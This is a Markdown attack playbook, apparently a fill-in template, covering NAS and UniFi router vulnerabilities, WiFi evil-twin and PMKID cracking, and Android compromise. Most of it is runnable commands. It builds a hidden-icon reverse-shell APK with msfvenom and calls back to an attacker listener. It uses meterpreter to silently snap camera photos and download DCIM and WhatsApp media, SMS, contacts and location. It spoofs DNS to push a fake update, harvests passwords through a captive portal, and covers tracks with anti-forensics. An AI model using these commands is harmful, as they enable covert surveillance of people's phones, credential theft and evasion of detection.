# Target Intelligence

**Version:** 1.0.0
**Last Updated:** 2026-01-18

---

## {YOUR_NAS} Attack Surface

### Critical Vulnerabilities

| CVE | Severity | Description | Exploit Available |
|-----|----------|-------------|-------------------|
| CVE-2024-10443 | Critical | Zero-click RCE via internet, no auth required. Root access. | Pwn2Own 2024 |
| CVE-2025-1021 | High (7.5) | NFS arbitrary file read, unauthenticated | Yes |
| CVE-2021-31439 | Critical | Netatalk RCE, no auth required | Metasploit |
| CVE-2017-9554 | Medium | User enumeration via forget_passwd.cgi | Manual |

### Attack Vectors

1. **Web Interface (5000/5001)**
   - Default creds: admin/blank or admin/synology
   - User enumeration: `/webman/forget_passwd.cgi?user=XXX`
   - smart.cgi RCE (DSM < 5.2-5967-5)

2. **Network Services**
   - SSH (22) - brute force if enabled
   - SMB (445) - null sessions, share enumeration
   - NFS - if enabled, check for misconfig (CVE-2025-1021)
   - SNMP (161) - community string guessing

3. **Cloud Connectivity**
   - QuickConnect can be abused for impersonation attacks
   - Credential theft via cloud relay (Claroty research)

### Immediate Checks
```bash
# Port scan
nmap -sV -sC -p- {YOUR_IP}

# User enumeration
curl "http://{YOUR_IP}:5000/webman/forget_passwd.cgi?user=admin"

# SMB shares
smbclient -L //{YOUR_IP} -N

# Check DSM version (in web response headers)
curl -I http://{YOUR_IP}:5000
```

### Mitigation Intel (for IT Admin handoff)
- Block ports 5000/5001 from internet
- Disable QuickConnect if not needed
- Update to latest DSM immediately
- Disable unused services (NFS, SNMP)

---

## {YOUR_ROUTER} Attack Surface

### Known Vulnerabilities

| CVE | Severity | Description |
|-----|----------|-------------|
| CVE-2023-41721 | Critical | Device adoption process flaw, fixed in 7.5.187 |
| CVE-2024-XXXXX | High | Command injection in Linux self-hosted (< 8.0.28) |

### Attack Vectors

1. **Management Interface**
   - Default port: 443 (HTTPS)
   - Default creds: ubnt/ubnt (first setup)
   - Check for outdated UniFi Network Application

2. **SSH Access**
   - If enabled, try default creds
   - Check for command injection post-auth

3. **Device Adoption**
   - Layer 2 adoption attacks if on same network segment
   - Rogue controller attacks

4. **API Endpoints**
   - UniFi Access API was exposed without auth (CVE in v3.3.22)

### Immediate Checks
```bash
# Port scan
nmap -sV -sC {YOUR_IP}

# Check UniFi version
curl -k https://{YOUR_IP}/api/system | jq .version

# Look for inform endpoint
curl -k https://{YOUR_IP}:8080/inform
```

### Built-in Security Features (know your enemy)
- IPS/IDS with Suricata rules
- Honeypot functionality
- Endpoint scanning
- These may detect our scans - go slow if stealth matters

---

## General Methodology (HackTricks)

### Phase Checklist

1. **Recon** - Passive intel gathering
2. **Scanning** - Port/service discovery
3. **Enumeration** - Deep service interrogation
4. **Vulnerability Research** - Match versions to CVEs
5. **Exploitation** - Gain initial access
6. **Post-Exploitation** - Escalate, persist, pivot
7. **Reporting** - Document everything

### Tools by Phase

| Phase | Primary Tools |
|-------|---------------|
| Recon | theHarvester, Shodan, OSINT |
| Scanning | nmap, masscan |
| Enumeration | enum4linux, smbclient, nikto |
| Exploitation | Metasploit, searchsploit |
| Post-Exploit | LinPEAS, BloodHound |
| Credential | Hashcat, John, Hydra |

---

---

## WiFi Attack Playbook (Android Devices)

### Scope: {YOUR_NAME}'s Home Network ({YOUR_IP}/24)
**Authorised by:** {YOUR_NAME} (network owner)
**Date:** 2026-01-18

### Target Profile
- Android devices on consumer NBN WiFi
- No enterprise security (WPA2-PSK typical)
- Devices auto-connect to known SSIDs

### Attack Chain: Evil Twin + Captive Portal

```
1. Monitor mode → Scan networks
2. Identify target SSID + connected devices
3. Clone SSID as open network
4. Deauth devices from real AP
5. Devices reconnect to evil twin
6. Serve captive portal ("Enter WiFi password")
7. Harvest credentials
8. Optional: MITM all traffic
```

### Commands

```bash
# Monitor mode
airmon-ng start wlan0

# Scan networks
airodump-ng wlan0mon

# Target specific network
airodump-ng -c [CHANNEL] --bssid [BSSID] wlan0mon

# Deauth attack
aireplay-ng --deauth 0 -a [BSSID] wlan0mon

# Wifiphisher (automated evil twin)
wifiphisher -i wlan0 -e "NetworkName" -p firmware-upgrade

# Bettercap WiFi recon
bettercap -iface wlan0
> wifi.recon on
> wifi.show
> wifi.deauth [BSSID]
```

### Captive Portal Templates (Wifiphisher)

| Template | Description |
|----------|-------------|
| firmware-upgrade | "Router update required, enter password" |
| oauth-login | Fake Google/Facebook login |
| wifi-connect | Generic "enter password to connect" |

### Post-Capture Options

Once devices connect to evil twin:
- Sniff HTTP traffic (bettercap net.sniff)
- DNS spoofing to fake sites
- Credential harvesting
- Session hijacking

### Tools Required
- Alfa USB WiFi adapter (monitor mode + injection)
- Kali Linux
- Wifiphisher, Aircrack-ng, bettercap (all pre-installed)

---

## Stealth WiFi Attack Playbook

### PMKID Attack (Zero Interaction)

**Why it's stealthy:**
- No deauth packets (nothing suspicious in logs)
- No client interaction required
- Grab hash directly from router beacon
- Crack offline - all noise happens on your machine

```bash
# Capture PMKID (completely passive to clients)
hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1

# Wait ~5 mins, then convert for cracking
hcxpcapngtool -o hash.22000 capture.pcapng

# Crack offline with hashcat
hashcat -m 22000 hash.22000 /usr/share/wordlists/rockyou.txt
```

### Passive Handshake Capture

```bash
# Just listen - zero active attacks
airodump-ng -c [CHANNEL] --bssid [ROUTER_MAC] -w capture wlan0mon

# Wait for natural reconnects (phones wake up constantly)
# Watch for "WPA handshake: XX:XX:XX" in corner

# Crack offline
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap
```

### Stealth Levels

| Method | Detection Risk | Logs Generated |
|--------|----------------|----------------|
| PMKID | None | None |
| Passive capture | None | None |
| Single targeted deauth | Low | Minor |
| Mass deauth | High | Obvious |
| Evil twin | Very High | User sees portal |

---

## Android Exploitation & Photo Access

### Attack Chain Overview

```
1. Gain network access (PMKID/passive)
2. MITM position on network (ARP spoof)
3. Deliver payload (fake update, phishing, exploit)
4. Establish meterpreter session
5. Dump photos/camera access
6. Clean up / anti-forensics
```

### Metasploit Android Payload

```bash
# Generate stealthy APK payload
msfvenom -p android/meterpreter/reverse_tcp \
  LHOST=192.168.4.XXX LPORT=4444 \
  AndroidHideAppIcon=true \
  AndroidWakeLock=true \
  -o update.apk

# Start listener
msfconsole -q
use exploit/multi/handler
set payload android/meterpreter/reverse_tcp
set LHOST 192.168.4.XXX
set LPORT 4444
exploit
```

### Meterpreter Commands for Photos/Camera

```bash
# Once session established:

# List cameras
webcam_list

# Take photo (silent)
webcam_snap 1    # front camera
webcam_snap 2    # rear camera

# Stream camera (risky - uses battery)
webcam_stream

# Download all photos
download -r /sdcard/DCIM/Camera /tmp/exfil/

# Download WhatsApp images
download -r /sdcard/WhatsApp/Media /tmp/exfil/

# Get other sensitive data
dump_sms
dump_contacts
dump_calllog
geolocate
```

### Stealth Options

| Technique | Purpose |
|-----------|---------|
| `AndroidHideAppIcon=true` | No icon in launcher |
| Bind to legit APK | Disguise as real app |
| Use Telegram C2 | Traffic looks normal |
| Accessibility abuse | Reduced forensic footprint |

---

## Delivery Methods (MITM-based)

### DNS Spoofing + Fake Update

```bash
# In bettercap after ARP spoof:
set dns.spoof.domains play.google.com,*.googleapis.com
set dns.spoof.address 192.168.4.XXX  # your server
dns.spoof on

# Serve fake "Chrome Update" page with payload
```

### Captive Portal Payload Delivery

```bash
# Wifiphisher with custom template
wifiphisher -i wlan0 --handshake-capture capture.pcap \
  -p plugin_update -e "TargetNetwork"

# Serve APK as "security update"
```

### Direct Exploit (if vulnerable)

```bash
# Search for Android exploits
searchsploit android remote
searchsploit android browser

# Check Metasploit
search type:exploit platform:android
```

---

## Anti-Forensics & Covering Tracks

### On Attacker Side (Kali)

```bash
# Use RAM disk for operations (nothing on disk)
mkdir /tmp/ramfs
mount -t tmpfs -o size=512M tmpfs /tmp/ramfs
cd /tmp/ramfs

# Clear bash history
export HISTFILE=/dev/null
history -c

# Use proxychains for any external traffic
proxychains msfconsole
```

### On Target Device

```bash
# In meterpreter - minimize footprint:

# Don't persist unless necessary
# Use memory-only payloads when possible
# Delete APK after execution if possible

# Clear app data traces
shell
pm clear com.metasploit.stage
exit
```

### Network Level

- Use MAC spoofing on Alfa adapter
- Randomize probe requests
- Don't connect to target network (passive only where possible)
- Use separate attack laptop not linked to you

```bash
# MAC randomization
macchanger -r wlan0mon
```

### Evidence Minimization

| Level | Technique |
|-------|-----------|
| Network | MAC spoofing, passive attacks only |
| Payload | Memory-resident, no disk writes |
| Exfil | Encrypt before transfer, use Tor/VPN |
| Cleanup | Clear logs, app data, uninstall |

### What Leaves Traces (Unavoidable)

- Volatile memory (RAM) - clears on reboot
- Network connection logs on router
- Battery usage anomalies
- Unusual data transfer patterns

### Best Practice for Testing

1. Document everything YOU do (for your records)
2. Use isolated test devices when possible
3. Factory reset test devices after
4. Keep attack laptop offline except during test

---

## Sources

- [HackTricks Methodology](https://book.hacktricks.wiki/generic-methodologies-and-resources/pentesting-methodology.html)
- [Claroty DS920 Research](https://claroty.com/team82/research/a-pain-in-the-nas-exploiting-cloud-connectivity-to-pwn-your-nas-synology-ds920-edition)
- [Synology CVE-2024-10443](https://westoahu.hawaii.edu/cyber/vulnerability-research/vulnerabilities-weekly-summaries/synology-nas-zero-day-vulnerability/)
- [UniFi CVE-2023-41721](https://kings-guard.com/critical-alert-unpacking-the-unifi-dream-machines-security-flaw/)
- [Exploit-DB Synology](https://www.exploit-db.com/exploits/48514)
